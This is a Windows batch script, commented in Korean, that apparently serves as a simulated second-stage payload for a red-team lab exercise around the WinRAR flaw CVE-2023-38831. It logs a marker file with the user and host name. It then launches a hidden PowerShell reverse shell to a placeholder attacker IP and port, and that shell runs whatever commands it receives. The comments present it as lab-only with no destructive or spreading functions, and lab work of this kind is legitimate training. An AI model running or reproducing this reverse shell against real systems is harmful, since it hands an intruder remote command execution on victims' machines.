@echo off
REM ============================================================
REM 2단계 모사 페이로드 — 하늘로지스 랩 전용 (S-06)
REM ============================================================
REM 동작: 실행 표식 파일 생성 + 랩 내부 리버스셸
REM 파괴·확산·지속성 기능 없음.
REM ============================================================

REM 실행 표식 (포렌식 증거)
echo [STAGE2] CVE-2023-38831 payload executed > "%TEMP%\skylogis_stage2_marker.txt"
echo Timestamp: %DATE% %TIME% >> "%TEMP%\skylogis_stage2_marker.txt"
echo User: %USERNAME% >> "%TEMP%\skylogis_stage2_marker.txt"
echo Host: %COMPUTERNAME% >> "%TEMP%\skylogis_stage2_marker.txt"

REM 리버스셸 (Kali 공인 IP — targets.env의 KALI_IP:KALI_LISTEN_PORT)
REM ※ 빌드 시 01-build-cve-2023-38831.py 가 아래 IP:PORT를 치환함
powershell -nop -w hidden -c "$c=New-Object System.Net.Sockets.TCPClient('__KALI_IP__',__KALI_PORT__);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length))-ne 0){$d=(New-Object -TypeName System.Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}"
